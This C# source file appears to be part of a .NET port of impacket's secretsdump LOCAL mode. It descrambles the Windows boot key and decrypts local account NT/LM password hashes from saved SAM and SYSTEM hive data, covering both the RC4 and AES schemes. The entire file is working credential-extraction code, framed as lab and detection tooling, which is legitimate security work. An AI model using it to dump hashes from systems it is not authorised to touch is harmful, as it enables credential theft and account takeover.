using System.Buffers.Binary;
using System.Security.Cryptography;
using System.Text;
using DotNetPacket.Protocols.Ntlm;

namespace DotNetPacket.Protocols.Dcerpc;

/// <summary>
/// Offline SAM-hive secret cryptography for <c>secretsdump.py</c>'s LOCAL mode, ported from
/// impacket's <c>examples/secretsdump.py</c> (<c>LocalOperations.getBootKey</c>,
/// <c>SAMHashes</c>) and <c>CryptoCommon</c>. Given the SYSTEM-hive syskey (bootKey) and the SAM
/// hive's domain <c>F</c> value plus per-user encrypted hash blobs, this decrypts the local
/// account NT/LM hashes. Both schemes are covered: the legacy RC4 layer (<c>SAM_HASH</c>,
/// pre-2016) and the modern AES-CBC layer (<c>SAM_HASH_AES</c>, Win10/2016+).
/// </summary>
/// <remarks>
/// This is decrypt-only and lab/offline-first: it operates on hive-derived blobs you already
/// extracted (e.g. via <c>reg save</c> / the MS-RRP SaveKey path), so a SOC can observe and
/// detect local secret extraction. The per-RID DES step is shared with <see cref="DrsCrypto"/>
/// (MS-SAMR 2.2.11.1). Pipeline per hash: unwrap the RC4 or AES layer keyed by the hashed
/// bootkey, then remove the per-RID DES layer.
/// </remarks>
public static class SamLocalCrypto
{
    // impacket secretsdump SAMHashes constants.
    private static readonly byte[] Qwerty = Encoding.ASCII.GetBytes("!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%\0");
    private static readonly byte[] Digits = Encoding.ASCII.GetBytes("0123456789012345678901234567890123456789\0");

    /// <summary>The constant mixed into the RC4 key when decrypting an NT hash (impacket NTPASSWORD).</summary>
    public static readonly byte[] NtPassword = Encoding.ASCII.GetBytes("NTPASSWORD\0");

    /// <summary>The constant mixed into the RC4 key when decrypting an LM hash (impacket LMPASSWORD).</summary>
    public static readonly byte[] LmPassword = Encoding.ASCII.GetBytes("LMPASSWORD\0");

    // DOMAIN_ACCOUNT_F: the Key0 blob begins at byte offset 104 (sum of the fixed fields).
    private const int Key0Offset = 104;

    /// <summary>
    /// Descrambles the 16-byte syskey/bootKey from the four concatenated class-name nibbles read
    /// off the SYSTEM hive (JD, Skew1, GBG, Data), applying impacket's fixed permutation.
    /// </summary>
    public static byte[] DescrambleBootKey(byte[] scrambled16)
    {
        if (scrambled16.Length != 16) throw new ArgumentException("bootKey scramble must be 16 bytes", nameof(scrambled16));
        int[] transforms = { 8, 5, 4, 2, 11, 9, 13, 3, 0, 6, 1, 12, 14, 10, 15, 7 };
        var boot = new byte[16];
        for (int i = 0; i < 16; i++) boot[i] = scrambled16[transforms[i]];
        return boot;
    }

    /// <summary>
    /// Computes the hashed bootkey from the SAM domain <c>F</c> value and the SYSTEM bootKey. Picks
    /// the RC4 scheme (F Key0 revision 0x01) or the AES scheme (0x02) exactly as impacket does.
    /// </summary>
    public static byte[] HashedBootKey(byte[] fValue, byte[] bootKey)
    {
        if (fValue.Length < Key0Offset + 1) throw new ArgumentException("F value too short", nameof(fValue));
        byte[] key0 = fValue[Key0Offset..];

        if (key0[0] == 0x01)
        {
            // SAM_KEY_DATA: Revision(4) Length(4) Salt(16) Key(16) CheckSum(16) Reserved(8).
            byte[] salt = key0[8..24];
            byte[] encKey = key0[24..40];
            byte[] checkSum = key0[40..56];
            byte[] rc4Key = Md5(Concat(salt, Qwerty, bootKey, Digits));
            byte[] hbk = NtlmCrypto.Rc4(rc4Key, Concat(encKey, checkSum)); // 32 bytes
            return hbk;
        }

        if (key0[0] == 0x02)
        {
            // SAM_KEY_DATA_AES: Revision(4) Length(4) CheckSumLen(4) DataLen(4) Salt(16) Data(:).
            int dataLen = (int)BinaryPrimitives.ReadUInt32LittleEndian(key0.AsSpan(12, 4));
            byte[] salt = key0[16..32];
            byte[] data = key0[32..(32 + dataLen)];
            return DecryptAesCbc(bootKey, data, salt);
        }

        throw new NotSupportedException($"Unknown SAM Key0 revision 0x{key0[0]:x2}");
    }

    /// <summary>
    /// Decrypts one 16-byte SAM hash. <paramref name="encrypted"/> is the hash body: for the legacy
    /// scheme pass the 16 encrypted bytes (SAM_HASH.Hash) with <paramref name="salt"/> null; for the
    /// AES scheme pass the ciphertext (SAM_HASH_AES.Hash) with its 16-byte Salt. <paramref name="constant"/>
    /// is <see cref="NtPassword"/> or <see cref="LmPassword"/>. Returns the decrypted NT/LM hash.
    /// </summary>
    public static byte[] DecryptHash(uint rid, byte[] encrypted, byte[] constant, byte[] hashedBootKey, byte[]? salt = null)
    {
        byte[] key;
        if (salt is null)
        {
            // Legacy: rc4Key = MD5(hashedBootKey[:16] || rid_le || constant); key = RC4(rc4Key, encrypted).
            Span<byte> ridLe = stackalloc byte[4];
            BinaryPrimitives.WriteUInt32LittleEndian(ridLe, rid);
            byte[] rc4Key = Md5(Concat(hashedBootKey[..16], ridLe.ToArray(), constant));
            key = NtlmCrypto.Rc4(rc4Key, encrypted);
        }
        else
        {
            // New style: key = AES-CBC-decrypt(hashedBootKey[:16], encrypted, iv=salt)[:16].
            key = DecryptAesCbc(hashedBootKey[..16], encrypted, salt)[..16];
        }

        // Remove the per-RID DES layer (shared with DCSync; MS-SAMR 2.2.11.1).
        return DrsCrypto.RemoveDesLayer(key[..16], rid);
    }

    /// <summary>
    /// AES-CBC decrypt matching impacket's CryptoCommon.decryptAES: a non-zero IV chains across
    /// 16-byte blocks (standard CBC); an all-zero IV re-initialises per block (ECB-equivalent).
    /// Input is zero-padded up to a 16-byte multiple.
    /// </summary>
    public static byte[] DecryptAesCbc(byte[] key, byte[] value, byte[] iv)
    {
        byte[] padded = value;
        if (padded.Length % 16 != 0)
        {
            var p = new byte[padded.Length + (16 - padded.Length % 16)];
            Array.Copy(padded, p, padded.Length);
            padded = p;
        }

        using var aes = Aes.Create();
        aes.Mode = CipherMode.CBC;
        aes.Padding = PaddingMode.None;
        aes.Key = key;

        bool zeroIv = Array.TrueForAll(iv, b => b == 0);
        if (!zeroIv)
        {
            using ICryptoTransform dec = aes.CreateDecryptor(key, iv);
            return dec.TransformFinalBlock(padded, 0, padded.Length);
        }

        var outBuf = new byte[padded.Length];
        byte[] zero = new byte[16];
        for (int i = 0; i < padded.Length; i += 16)
        {
            using ICryptoTransform dec = aes.CreateDecryptor(key, zero);
            byte[] block = dec.TransformFinalBlock(padded, i, 16);
            Array.Copy(block, 0, outBuf, i, 16);
        }
        return outBuf;
    }

    private static byte[] Md5(byte[] data) => MD5.HashData(data);

    private static byte[] Concat(params byte[][] parts)
    {
        int len = 0;
        foreach (byte[] p in parts) len += p.Length;
        var r = new byte[len];
        int o = 0;
        foreach (byte[] p in parts) { Array.Copy(p, 0, r, o, p.Length); o += p.Length; }
        return r;
    }
}
